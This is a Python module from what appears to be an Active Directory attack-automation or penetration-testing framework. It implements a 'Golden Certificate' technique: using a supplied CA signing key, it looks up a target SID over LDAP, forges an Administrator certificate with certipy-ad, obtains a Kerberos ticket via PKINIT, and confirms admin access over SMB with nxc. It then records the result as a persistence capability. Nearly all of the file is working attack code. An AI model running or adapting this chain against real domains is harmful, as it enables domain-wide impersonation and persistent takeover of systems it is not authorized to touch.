"""GOLDEN-CERT: forge a domain certificate with an operator-supplied CA key.

The CA PFX is an out-of-band prerequisite and remains operator-owned. Only the
freshly forged PFX and its Kerberos cache are created here; both are destroyed
on every path. A successful forge command is never proof: PKINIT and an exact
principal-bound ticket login with admin rights must both succeed.
"""
from __future__ import annotations

import base64
import binascii
import os
import re
import tempfile
from pathlib import Path

from .. import netresolve, probes, proof, states
from ..identity import CredentialScopeError, resolve_credential
from ..recommend import ParamSpec, values
from ._credential_common import _SnapshotPath
from .adcs_esc1 import _RE_AUTH_OK, _RE_CCACHE
from .base import CAP_CCACHE, CAP_PFX, Capability, ValidationExecutor, StepRecord, redact_argv
from .forge_common import _reauth_identity_ok, _shred


_SID = re.compile(r"^S-1-5-21-\d+-\d+-\d+-\d+$")
_LDAP_RESPONSE = re.compile(r"\[\+\]\s*Response for object:", re.I)


def _ldap_escape(value: str) -> str:
    """Escape an account label before inserting it into an LDAP filter."""
    return "".join({"\\": r"\5c", "*": r"\2a", "(": r"\28",
                    ")": r"\29", "\0": r"\00"}.get(char, char) for char in value)


def _lookup_user_sid(ctx, account: str) -> tuple[str | None, StepRecord]:
    """Resolve exactly one matching account's full SID, or fail closed."""
    cfg = ctx.config
    ldap_filter = f"(sAMAccountName={_ldap_escape(account)})"
    argv = ["nxc", "ldap", cfg.dc_ip, *netresolve.nxc_auth_flags(cfg),
            "--query", ldap_filter, "sAMAccountName objectSid"]
    res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s)
    out = probes._text(res)
    name = probes._extract_attr(out, "sAMAccountName")
    sid = probes._extract_attr(out, "objectSid")
    found = (res.returncode == 0 and not res.timed_out and not res.error
             and len(_LDAP_RESPONSE.findall(out)) == 1
             and name is not None and name.casefold() == account.casefold()
             and sid is not None and bool(_SID.fullmatch(sid)))
    return (sid if found else None,
            StepRecord("resolve_user_sid", found, redact_argv(argv), res.returncode))


class GoldenCertExecutor(ValidationExecutor):
    technique = "GOLDEN-CERT"
    technique_class = "adcs"
    terminal_kind = "authn_success"
    mutating = False
    verified_recipe = True
    pre = frozenset({states.S0_USER_CREDS})
    eff = frozenset({states.S_PERSISTENCE})
    recipe_ref = ("validated CA key bundle -> certipy-ad forge -ca-pfx "
                  "-upn -sid -crl ldap:/// -> certipy-ad auth -> "
                  "nxc smb --use-kcache (principal-bound Pwn3d)")

    def chain_pre(self, ctx, finding):
        if getattr(ctx.config, "ca_pfx_path", None):
            return frozenset({states.S0_USER_CREDS})
        return frozenset({states.S_CA_SIGNING_KEY})

    def accepts_key(self, ctx, finding, cap):
        return (cap.channel == CAP_PFX and cap.state == states.S_CA_SIGNING_KEY
                and cap.value and Path(cap.value).is_file()
                and cap.domain.casefold() == ctx.config.domain.casefold())

    def param_specs(self, ctx, finding):
        e = finding.entity or {}
        return [
            ParamSpec("forged_user", "free", "UPN of the principal to forge.",
                      e.get("forged_user") or "Administrator", "Must match the target SID."),
            ParamSpec("user_sid", "free", "Full SID of the forged principal (optional).",
                      e.get("user_sid") or "", "The engine resolves it from LDAP when omitted.",
                      required=False),
            ParamSpec("ca_credential", "credential_selector",
                      "Canonical PFX selector for a retained CA signing-key bundle.",
                      e.get("ca_credential") or "",
                      "Use the shared credential inventory populated by CA-KEY-BACKUP.",
                      required=False, credential_types=("pfx",)),
            ParamSpec("reauth_target", "target_host", "Domain host for ticket-backed admin proof.",
                      e.get("reauth_target") or finding.host or ctx.config.dc_ip,
                      "The forged certificate must provide admin access to this host."),
        ]

    def target_identity(self, ctx, finding, params):
        return ctx.config.resolve_target_identity(values(params)["reauth_target"])

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"certipy-ad forge -ca-pfx *** -upn {v['forged_user']}@{ctx.config.domain} "
            f"-sid {v['user_sid'] or '<LDAP-resolved SID>'} -crl ldap:///",
            "certipy-ad auth -pfx *** -dc-ip <DC> (PKINIT)",
            f"nxc smb {v['reauth_target']} --use-kcache (principal-bound Pwn3d terminal)",
        ]

    def execute(self, ctx, finding, params):
        cfg, v = ctx.config, values(params)
        steps, errors = [], []
        gate = {"classifier": "not_required", "op": None}
        ca_pfx = (ctx.input_caps or {}).get("pfx") or getattr(cfg, "ca_pfx_path", None)
        ca_pfx_bytes = None
        selector = v.get("ca_credential") or ""
        if not ca_pfx and selector:
            store = getattr(cfg, "_credential_store", None)
            if store is None:
                errors.append("ca_credential_store_unavailable")
                return self._artifact(steps, gate, None, False, errors)
            try:
                selected = resolve_credential(
                    store, selector, allowed_secret_types={"pfx"},
                )
            except CredentialScopeError:
                errors.append("ca_credential_unresolved")
                return self._artifact(steps, gate, None, False, errors)
            if selected.get("secret_type") != "pfx":
                errors.append("ca_credential_not_pfx")
                return self._artifact(steps, gate, None, False, errors)
            if str(selected.get("domain") or "").casefold() != cfg.domain.casefold():
                errors.append("ca_credential_scope_mismatch")
                return self._artifact(steps, gate, None, False, errors)
            try:
                ca_pfx_bytes = base64.b64decode(selected.get("value"), validate=True)
            except (TypeError, ValueError, binascii.Error):
                ca_pfx_bytes = None
            if not ca_pfx_bytes:
                errors.append("ca_credential_invalid")
                return self._artifact(steps, gate, None, False, errors)
        if not ca_pfx and not ca_pfx_bytes:
            errors.append("ca_key_unavailable")
            return self._artifact(steps, gate, None, False, errors)
        if ca_pfx and not Path(ca_pfx).is_file():
            errors.append("ca_key_unavailable")
            return self._artifact(steps, gate, None, False, errors)
        if v["user_sid"] and not _SID.fullmatch(v["user_sid"]):
            errors.append("invalid_user_sid")
            return self._artifact(steps, gate, None, False, errors)

        forged_user = v["forged_user"].split("@", 1)[0]
        upn = (v["forged_user"] if "@" in v["forged_user"]
               else f"{forged_user}@{cfg.domain}")
        sid = v["user_sid"]
        if not sid:
            sid, lookup_step = _lookup_user_sid(ctx, forged_user)
            steps.append(lookup_step)
            if not sid:
                errors.append("user_sid_unresolved")
                return self._artifact(steps, gate, None, False, errors)
        Path(ctx.output_dir).mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(prefix="golden-cert-", dir=ctx.output_dir) as scratch:
            folder = Path(scratch)
            if ca_pfx_bytes:
                selected_path = folder / "ca-signing-key.pfx"
                fd = os.open(selected_path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
                with os.fdopen(fd, "wb") as stream:
                    stream.write(ca_pfx_bytes)
                ca_pfx = str(selected_path)
            forged_pfx = folder / "forged.pfx"
            forge_argv = ["certipy-ad", "forge", "-ca-pfx", ca_pfx, "-upn", upn,
                          "-sid", sid, "-crl", "ldap:///",
                          "-out", forged_pfx.name]
            try:
                res = ctx.runner.run(forge_argv, timeout=cfg.tool_timeout_s,
                                     cwd=scratch, env={"KRB5CCNAME": None})
                forged = (res.returncode == 0 and not res.timed_out and not res.error
                          and forged_pfx.is_file())
                steps.append(StepRecord("forge", forged, redact_argv(forge_argv), res.returncode))
                if not forged:
                    errors.append("forge_failed")
                    return self._artifact(steps, gate, None, False, errors)

                auth_argv = ["certipy-ad", "auth", "-pfx", str(forged_pfx),
                             "-dc-ip", cfg.dc_ip]
                res = ctx.runner.run(auth_argv, timeout=cfg.tool_timeout_s,
                                     cwd=scratch, env={"KRB5CCNAME": None})
                out = (res.stdout or "") + (res.stderr or "")
                match = _RE_CCACHE.search(out)
                # Ignore paths outside our isolated directory, including a stale
                # cache reported by a tool or injected through the environment.
                cache = folder / Path(match.group(1)).name if match else None
                authenticated = (res.returncode == 0 and bool(_RE_AUTH_OK.search(out))
                                 and cache is not None and cache.is_file()
                                 and forged_user.casefold() in out.casefold())
                steps.append(StepRecord("pkinit", authenticated,
                                        redact_argv(auth_argv), res.returncode))
                if not authenticated:
                    errors.append("pkinit_failed")
                    return self._artifact(steps, gate, None, False, errors)

                access_argv = ["nxc", "smb", v["reauth_target"], "--use-kcache",
                               *netresolve.nxc_kerberos_flags(cfg)]
                res = ctx.runner.run(access_argv, timeout=cfg.tool_timeout_s,
                                     env={"KRB5CCNAME": str(cache)}, cwd=scratch)
                access = (res.returncode == 0 and
                          _reauth_identity_ok(res.stdout or "", forged_user))
                steps.append(StepRecord("ticket_admin_access", access,
                                        redact_argv(access_argv), res.returncode))
                if not access:
                    errors.append("ticket_admin_access_failed")
                terminal = proof.build_terminal_fact(
                    self.terminal_kind, ok=access, impersonated=upn,
                    predicate=(f"forged a certificate for {upn} with the CA key, "
                               f"obtained a PKINIT ticket, and authenticated as admin to "
                               f"{v['reauth_target']} through that ticket"),
                    proof_token=proof.proof_token(self.technique, cfg.domain, upn,
                                                  v["reauth_target"], "authn_success"),
                    extra={"forged_user": upn})
                artifact = self._artifact(steps, gate, terminal, access, errors)
                if access:
                    artifact["_ccache_bytes"] = cache.read_bytes()
                    artifact["_forged_principal"] = upn
                return artifact
            finally:
                _shred(folder)

    def produced(self, ctx, finding, params, artifact):
        if not artifact.get("complete") or not artifact.get("_ccache_bytes"):
            return []
        if "_ccache_snapshot" not in artifact:
            artifact["_ccache_snapshot"] = _SnapshotPath(artifact["_ccache_bytes"], "ccache")
        return [Capability(state=states.S_PERSISTENCE, channel=CAP_CCACHE,
                           value=artifact["_ccache_snapshot"],
                           principal=artifact.get("_forged_principal"),
                           domain=ctx.config.domain, source_technique=self.technique)]

    @staticmethod
    def _artifact(steps, gate, terminal, complete, errors):
        return {"steps": [s.as_step() for s in steps], "gate": gate,
                "mutation": {"applied": False,
                             "rollback": {"performed": False, "verified": True,
                                          "method": None}},
                "terminal_fact": terminal, "complete": complete, "errors": errors}
